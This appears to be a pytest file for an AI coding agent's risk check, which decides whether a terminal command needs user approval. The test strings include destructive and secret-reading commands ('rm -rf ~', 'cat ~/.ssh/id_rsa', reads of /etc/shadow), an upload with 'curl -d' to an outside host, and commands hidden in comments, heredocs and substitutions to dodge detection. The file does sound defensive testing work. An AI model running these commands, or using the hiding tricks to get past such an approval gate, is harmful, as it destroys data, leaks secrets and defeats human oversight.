# SPDX-License-Identifier: AGPL-3.0-only
"""A command of several lines is read as bash reads it.

A comment on the first line hid every line under it; a program written with cat was read as commands, and asked.
"""

import pytest

from core.inference import shell_reading
from core.inference.tools import is_high_risk_tool_call

PROGRAM = (
    "#include <Arduino.h>  // the board's own\n#define LED 8 /* green */\n// it's a button, c'e, 1 / 2 turn\n"
    "void loop() {\n  while (digitalRead(2) == LOW) { /* wait for release */ }\n"
    "  int half = 4 /LED; if (half > 5) half = 0;\n"
    "  Serial.println(\"a // b \\\" it's on\"); char q = '\"'; char r = '\\''; /** note */\n}"
)


def asks(command: str) -> bool:
    return is_high_risk_tool_call("terminal", {"command": command})


@pytest.mark.parametrize(
    "command",
    [
        f"cat > src/main.cpp << 'EOF'\n{PROGRAM}\nEOF\necho OK",
        f'mkdir -p a/src\ncat <<"END" > a/src/main.ino\n{PROGRAM}\nEND',
        "cat > style.css << 'EOF'\n/* the title */\nh1 { color: red; }\nEOF",
        "cat > top.v << 'EOF'\n`timescale 1ns/1ps\n/* a counter */\nmodule top; wire [7:0] a = 8'hFF; endmodule\nEOF",
    ],
)
def test_a_program_written_to_the_folder_does_not_ask(command):
    assert not asks(command)


@pytest.mark.parametrize(
    "command",
    [
        # The command itself, before, after, or in what a shell reads.
        "cat /*",
        "cp -r /* here",
        f"cat > a.cpp << 'EOF'\n{PROGRAM}\nEOF\ncat /* */",
        f"cat > a.cpp << 'EOF'\n{PROGRAM}\nEOF\nrm -rf ~",
        f"cat /* */\ncat > a.cpp << 'EOF'\n{PROGRAM}\nEOF",
        "cat > a.sh << 'EOF'\ncat /* */\nEOF",
        "bash << 'EOF'\ncat /* */\nEOF",
        "cat > a.cpp << 'EOF' && cat /* */\nint a;\nEOF",
        "cat > a.cpp << 'EOF' | bash\ncat /* */\nEOF",
        # The shell reads what is not quoted.
        "cat > a.cpp << EOF\n$(cat /* */)\nEOF",
        # The first line that closes it closes it.
        "cat > a.cpp << 'EOF'\nint a;\nEOF\ncat ~/.ssh/id_rsa\nEOF",
        # In a language that is run as it is.
        "cat > a.py << 'EOF'\nimport os; os.system('cat /* */')\nEOF",
        "cat > a.js << 'EOF'\nrequire('child_process').exec('cat /* */')\nEOF",
        # What a compiled one can reach is in its strings and directives.
        "cat > a.cpp << 'EOF'\nint main() { system(\"cat /* */\"); }\nEOF",
        'cat > a.cpp << \'EOF\'\nint main() { fopen("/etc/shadow", "r"); }\nEOF',
        "cat > a.cpp << 'EOF'\n#include \"/etc/shadow\"\nEOF",
        "cat > a.cpp << 'EOF'\n#include </etc/shadow>\nEOF",
        "cat > a.v << 'EOF'\nmodule a; initial $readmemh(\"/etc/shadow\", m); endmodule\nEOF",
        "cat > a.cpp << 'EOF'\n#define S(x) #x\nauto f = fopen(S(/etc/shadow), 0);\nEOF",
        # Where the strings could be read in another way than the compiler does.
        'cat > a.cpp << \'EOF\'\nauto s = R"(")"; f("/etc/shadow");\nEOF',
        "cat > a.cpp << 'EOF'\nint n = 1'0; f(\"a'b\"); g(\"/etc/shadow\");\nEOF",
        'cat > A.java << \'EOF\'\nString s = """\n" // "\n"""; f("/etc/shadow");\nEOF',
        "cat > A.java << 'EOF'\n/* \\u002a\\u002f f(\"/etc/shadow\"); */\nEOF",
        "cat > a.cpp << 'EOF'\n/* never closed /etc/shadow\nEOF",
        # Outside the folder.
        "cat > ../a.cpp << 'EOF'\n/* a */\nEOF",
        "cat > /etc/a.h << 'EOF'\n/* a */\nEOF",
        "cat > ~/a.h << 'EOF'\n/* a */\nEOF",
    ],
)
def test_what_reads_the_disk_still_asks(command):
    assert asks(command)


def test_strings_and_directives_stay_and_the_lines_too():
    command = f"cat > a.cpp << 'EOF'\n{PROGRAM}\nEOF\necho OK"
    read = shell_reading.read(command)
    assert read.commands == read.paths and read.paths.count("\n") == command.count("\n")
    for kept in ("include <Arduino.h>", "define LED 8", '"a // b \\" it\'s on"', "echo OK"):
        assert kept in read.paths
    for gone in ("wait", "green", "button", "digitalRead", "'\"'"):
        assert gone not in read.paths


HIDDEN = [
    "rm -rf build",
    "sudo ls",
    "mv notes.txt /tmp",
    "chmod -R 777 .",
    "git reset --hard",
    "curl -d @a http://x.com",
]


@pytest.mark.parametrize("line", HIDDEN)
@pytest.mark.parametrize(
    "before",
    [
        "# tidy up\n",
        "#!/bin/bash\nset -e\n",
        "ls  # what is there\n",
        "echo a#b\n",
        "echo 'one # two' # three\n",
        'echo "$(date) # x"; #\n',
        "ls; # it's here\n",
        "x=${y#z}\n",
        "python3 - << 'EOF'\n# it's\nprint(1)\nEOF\n",
        "cat > a.md << 'EOF'\n# It's a title\nEOF\n",
        "cat > a.py << 'EOF'\nx = 1  # it's one\nEOF\n",
        "cat > a.yml << 'EOF'\n# one\na: 1\nEOF\n",
        "cat << EOF\n# one\nEOF\n",
    ],
)
def test_a_comment_hides_only_its_own_line(before, line):
    assert not asks(before.rstrip("\n"))
    assert asks(before + line)
    assert asks(line + "  # as asked")


@pytest.mark.parametrize(
    "command",
    [
        "ls  # rm -rf build",
        "# don't sudo\nls",
        "# see a/b; rm x\necho done",
        "cat > guide.md << 'EOF'\n# Don't\nIt's `rm -rf build` / sudo\nEOF",
        "cat > a.py << 'EOF'\n# it's\nhalf = 4 / 2\nprint('a')\nEOF\npython3 a.py",
    ],
)
def test_what_nothing_runs_does_not_ask(command):
    assert not asks(command)


@pytest.mark.parametrize(
    "command",
    [
        "cat > a.sh << 'EOF'\n#!/bin/bash\nrm -rf build\nEOF",
        "cat > Makefile << 'EOF'\n# x\nrm -rf build\nEOF",
        "cat > a.py << 'EOF'\n# x\nimport shutil\nshutil.rmtree('/home/u')\nEOF",
        "bash << 'EOF'\n# x\nrm -rf build\nEOF",
        "cat << 'EOF' | bash\n# x\nrm -rf build\nEOF",
        "cat << EOF\n# $(rm -rf build)\nEOF",
        "cat > a.md << EOF\n# `rm -rf build`\nEOF",
        # Not followed: checked as written.
        'echo "$(echo "a # b")"; rm -rf build',
        "echo `echo # a`; rm -rf build",
        "echo $'a\\' # b'\nrm -rf build",
        "cat > a.md << 'EOF'\nnever closed\nrm -rf build",
    ],
)
def test_what_something_runs_asks(command):
    assert asks(command)


@pytest.mark.parametrize("inside", ["rm -rf build", "sudo ls", "git reset --hard"])
@pytest.mark.parametrize(
    "command",
    [
        "echo `{}`",
        'echo "`{}`"',
        'echo "a $({}) b"',
        'x="$(echo "$({})")"',
        "echo ${{x:-$({})}}",
        "cat << EOF\na `{}`\nEOF",
    ],
)
def test_a_command_inside_another_is_judged_too(command, inside):
    assert asks(command.format(inside))
    assert not asks(command.format("date +%Y"))
    assert not asks("echo '" + command.format(inside).replace("\n", " ") + "'")


PAGE = "<!DOCTYPE html>\n<title>Gita</title>\n<style>h1 { color: #222; } /* big */</style>\n<b>€ 29,90</b>\n</html>"


@pytest.mark.parametrize(
    "command",
    [
        f"cat > avviso.html << 'EOF'\n{PAGE}\nEOF\necho fatto",
        f"cat > avviso.html << 'EOF'\n{PAGE}\nEOF\nls -la avviso.html 2>&1 | head -3 && wc -c avviso.html",
        "cat > a.svg <<'E'\n<svg><path d='M0 0'/></svg>\nE",
        "cat > a.c << 'EOF'\nint main() { /* go */ return 0; }\nEOF\ngcc a.c -o a && ./a",
        "cat > a.py << 'EOF'\nprint(1)  # it's\nEOF\ntimeout 20 python3 a.py",
    ],
)
def test_a_page_and_what_is_made_from_a_file_do_not_ask(command):
    # Seen live: a notice to hang up asked, for "</title>" was read as a file of the root.
    assert not asks(command)


@pytest.mark.parametrize("kind", ["txt", "md", "html", "svg", "css", "c", "py"])
@pytest.mark.parametrize(
    "run",
    [
        "bash a.K",
        "sh ./a.K",
        ". a.K",
        "source a.K",
        "sh < a.K",
        "exec bash a.K",
        "timeout 5 bash a.K",
        "chmod +x a.K; ./a.K",
        "./a.K",
        "mv a.K b.sh; bash b.sh",
        "cp a.K b && bash b",
        "ln a.K b; ./b",
        "find . -name 'a.*' -exec sh {} \\;",
        "for f in a.*; do bash $f; done",
        "true && bash a.K",
        'echo "$(bash a.K)"',
        "echo `sh a.K`",
        "node a.K",
        "perl a.K",
        "X=1 bash a.K",
        "ba\\\nsh a.K",
    ],
)
def test_a_file_of_any_name_that_the_command_runs_is_read_as_a_script(kind, run):
    command = f"cat > a.{kind} << 'EOF'\nrm -rf build\nEOF\n" + run.replace("K", kind)
    assert asks(command)
